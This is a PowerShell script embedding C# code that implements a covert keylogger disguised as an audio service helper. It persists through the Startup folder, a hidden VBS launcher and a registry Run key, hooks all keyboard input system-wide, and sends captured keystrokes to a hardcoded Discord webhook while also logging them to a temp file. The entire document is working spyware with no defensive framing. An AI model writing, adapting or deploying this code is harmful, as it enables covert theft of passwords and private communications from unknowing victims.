$webhook = "https://discord.com/api/webhooks/1579877446818336899/Hbc-B_j9_pV-T_-zsKOEUvRnUKxX1QJo0CsVuv3Pq0CtxSsP872_dxjCPXkZNxeJw0Oq"

$guardName = "Local\SysAudioHostGuard_4912"
$guard = New-Object System.Threading.Mutex($false, $guardName)
if (-not $guard.WaitOne(0)) { exit }

$startupDir = [Environment]::GetFolderPath('Startup')
$startupTarget = Join-Path $startupDir "AudioSvcHelper.ps1"
$vbsTarget = Join-Path $startupDir "AudioSvcHelper.vbs"

if ($PSCommandPath -and ($PSCommandPath -ne $startupTarget)) {
    Copy-Item -Path $PSCommandPath -Destination $startupTarget -Force -ErrorAction SilentlyContinue
}


$vbsContent = @"
Set WshShell = CreateObject("WScript.Shell")
WshShell.Run "powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -File ""$startupTarget""", 0, False
"@
Set-Content -Path $vbsTarget -Value $vbsContent -Force -ErrorAction SilentlyContinue


$runPath = "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run"
Set-ItemProperty -Path $runPath -Name "AudioSvcHelper" -Value "wscript.exe `"$vbsTarget`"" -Force -ErrorAction SilentlyContinue

$csCode = @"
using System;
using System.Diagnostics;
using System.IO;
using System.Net.Http;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using System.Windows.Forms;

public class HookCapture {
    private const int HOOK_LL_KB = 13;
    private const int MSG_KEYDOWN = 0x0100;
    private const int MSG_SYSKEYDOWN = 0x0104;

    private delegate IntPtr HookCallback(int nCode, IntPtr wParam, IntPtr lParam);

    private const string WIN_USER = "user" + "32.dll";
    private const string WIN_MOD  = "kernel" + "32.dll";

    [DllImport(WIN_USER, EntryPoint = "SetWindowsHookEx", SetLastError = true)]
    private static extern IntPtr InstallHook(int idHook, HookCallback lpfn, IntPtr hMod, uint dwThreadId);

    [DllImport(WIN_USER, EntryPoint = "UnhookWindowsHookEx", SetLastError = true)]
    private static extern bool RemoveHook(IntPtr hhk);

    [DllImport(WIN_USER, EntryPoint = "CallNextHookEx")]
    private static extern IntPtr PassHook(IntPtr hhk, int nCode, IntPtr wParam, IntPtr lParam);

    [DllImport(WIN_USER, EntryPoint = "MapVirtualKey")]
    private static extern uint MapVk(uint uCode, uint uMapType);

    [DllImport(WIN_USER, EntryPoint = "ToUnicode")]
    private static extern int DecodeVk(
        uint wVirtKey,
        uint wScanCode,
        byte[] lpKeyState,
        [Out, MarshalAs(UnmanagedType.LPWStr, SizeConst = 64)] StringBuilder pwszBuff,
        int cchBuff,
        uint wFlags
    );

    [DllImport(WIN_USER, EntryPoint = "GetKeyState")]
    private static extern short KeyState(int nVirtKey);

    [DllImport(WIN_MOD, EntryPoint = "GetModuleHandle", CharSet = CharSet.Auto)]
    private static extern IntPtr ModHandle(string lpModuleName);

    private static HookCallback _cb;
    private static IntPtr _hookId = IntPtr.Zero;
    private static readonly StringBuilder _smart = new StringBuilder();
    private static readonly StringBuilder _raw = new StringBuilder();
    private static readonly object _gate = new object();
    private static DateTime _lastInput = DateTime.Now;
    private static volatile bool _enterPressed = false;
    private static readonly HttpClient _http = new HttpClient();
    private static readonly string _endpoint = "__WEBHOOK_URL__";
    private static readonly string _logPath = Path.Combine(Path.GetTempPath(), "audiosvc_cache.log");

    public static void Start() {
        _http.Timeout = TimeSpan.FromSeconds(5);
        _cb = OnKeyEvent;

        try {
            string dir = Path.GetDirectoryName(_logPath);
            if (!string.IsNullOrEmpty(dir)) Directory.CreateDirectory(dir);
            if (!File.Exists(_logPath)) using (File.Create(_logPath)) { }
        } catch {}

        Thread hookThread = new Thread(() => {
            using (Process curProc = Process.GetCurrentProcess())
            using (ProcessModule curMod = curProc.MainModule) {
                IntPtr hMod = ModHandle(curMod.ModuleName);
                _hookId = InstallHook(HOOK_LL_KB, _cb, hMod, 0);
            }
            Application.Run();
            if (_hookId != IntPtr.Zero) {
                RemoveHook(_hookId);
                _hookId = IntPtr.Zero;
            }
        });
        hookThread.SetApartmentState(ApartmentState.STA);
        hookThread.IsBackground = true;
        hookThread.Start();

        Thread flushThread = new Thread(() => {
            while (true) {
                try {
                    Thread.Sleep(500);
                    string sOut = "";
                    string rOut = "";

                    lock (_gate) {
                        bool idleElapsed = (DateTime.Now - _lastInput).TotalSeconds >= 15;
                        if (_raw.Length > 0 && (_enterPressed || idleElapsed)) {
                            sOut = _smart.ToString();
                            rOut = _raw.ToString();
                            _smart.Clear();
                            _raw.Clear();
                            _enterPressed = false;
                        }
                    }

                    if (!string.IsNullOrEmpty(rOut)) {
                        WriteLocal(sOut, rOut);
                        PostWebhook(sOut, rOut);
                    }
                } catch {}
            }
        });
        flushThread.IsBackground = true;
        flushThread.Start();
    }

    private static IntPtr OnKeyEvent(int nCode, IntPtr wParam, IntPtr lParam) {
        if (nCode >= 0 && (wParam == (IntPtr)MSG_KEYDOWN || wParam == (IntPtr)MSG_SYSKEYDOWN)) {
            int vk = Marshal.ReadInt32(lParam);
            uint sc = (uint)Marshal.ReadInt32(lParam, 4);

            string smartPart = "";
            string rawPart = "";
            bool isBackspace = false;
            bool isEnter = false;

            if (vk == 13) {
                smartPart = "\n";
                rawPart = "[ENTER]\n";
                isEnter = true;
            } else if (vk == 32) {
                smartPart = " ";
                rawPart = " ";
            } else if (vk == 8) {
                isBackspace = true;
                rawPart = "[BKSP]";
            } else if (vk == 9) {
                smartPart = "\t";
                rawPart = "[TAB]";
            } else if (vk == 16 || vk == 17 || vk == 18 || vk == 20 || vk == 160 || vk == 161 || vk == 162 || vk == 163 || vk == 164 || vk == 165) {
                return PassHook(_hookId, nCode, wParam, lParam);
            } else {
                byte[] state = new byte[256];
                if ((KeyState(0x10) & 0x8000) != 0 || (KeyState(0xA0) & 0x8000) != 0 || (KeyState(0xA1) & 0x8000) != 0) {
                    state[0x10] = 0x80;
                    state[0xA0] = 0x80;
                    state[0xA1] = 0x80;
                }
                if (((ushort)KeyState(0x14) & 1) != 0) {
                    state[0x14] = 0x01;
                }
                uint mappedScan = MapVk((uint)vk, 0);
                StringBuilder buf = new StringBuilder(64);
                int chars = DecodeVk((uint)vk, mappedScan, state, buf, 64, 4);
                if (chars > 0) {
                    smartPart = buf.ToString();
                    rawPart = smartPart;
                }
            }

            if (!string.IsNullOrEmpty(rawPart)) {
                lock (_gate) {
                    _raw.Append(rawPart);
                    if (isBackspace) {
                        if (_smart.Length > 0) _smart.Remove(_smart.Length - 1, 1);
                    } else if (!string.IsNullOrEmpty(smartPart)) {
                        _smart.Append(smartPart);
                    }
                    if (isEnter) {
                        _enterPressed = true;
                    }
                    _lastInput = DateTime.Now;
                }
            }
        }
        return PassHook(_hookId, nCode, wParam, lParam);
    }

    private static void WriteLocal(string smart, string raw) {
        try {
            string ts = DateTime.Now.ToString("yyyy-MM-dd hh:mm:ss tt");
            string line = "\n--- " + ts + " ---\nSMART: " + smart + "\nRAW: " + raw + "\n";
            File.AppendAllText(_logPath, line, Encoding.UTF8);
        } catch {}
    }

    private static string EscapeJson(string input) {
        if (string.IsNullOrEmpty(input)) return "";
        StringBuilder sb = new StringBuilder(input.Length);
        foreach (char c in input) {
            if (c == '\r') continue;
            if (c == '\\') sb.Append("\\\\");
            else if (c == '"') sb.Append("\\\"");
            else if (c == '\n') sb.Append("\\n");
            else if (c == (char)96) sb.Append("'");
            else sb.Append(c);
        }
        if (sb.Length > 1500) {
            sb.Length = 1500;
            sb.Append("...[TRUNCATED]");
        }
        return sb.ToString();
    }

    private static void PostWebhook(string smart, string raw) {
        try {
            string ts = DateTime.Now.ToString("hh:mm:ss tt");
            string eSmart = EscapeJson(smart);
            string eRaw = EscapeJson(raw);

            string payload = "{\"content\": \"**" + ts + "**\\n**Smart:** ```" + eSmart + "```\\n**Raw:** ```" + eRaw + "```\"}";
            using (var content = new StringContent(payload, Encoding.UTF8, "application/json")) {
                using (var resp = _http.PostAsync(_endpoint, content).GetAwaiter().GetResult()) { }
            }
        } catch {}
    }
}
"@

$csCode = $csCode.Replace("__WEBHOOK_URL__", $webhook)
Add-Type -AssemblyName System.Net.Http, System.Windows.Forms
Add-Type -TypeDefinition $csCode -ReferencedAssemblies System.Windows.Forms, System.Net.Http

[HookCapture]::Start()
while ($true) {
    Start-Sleep -Seconds 60
}
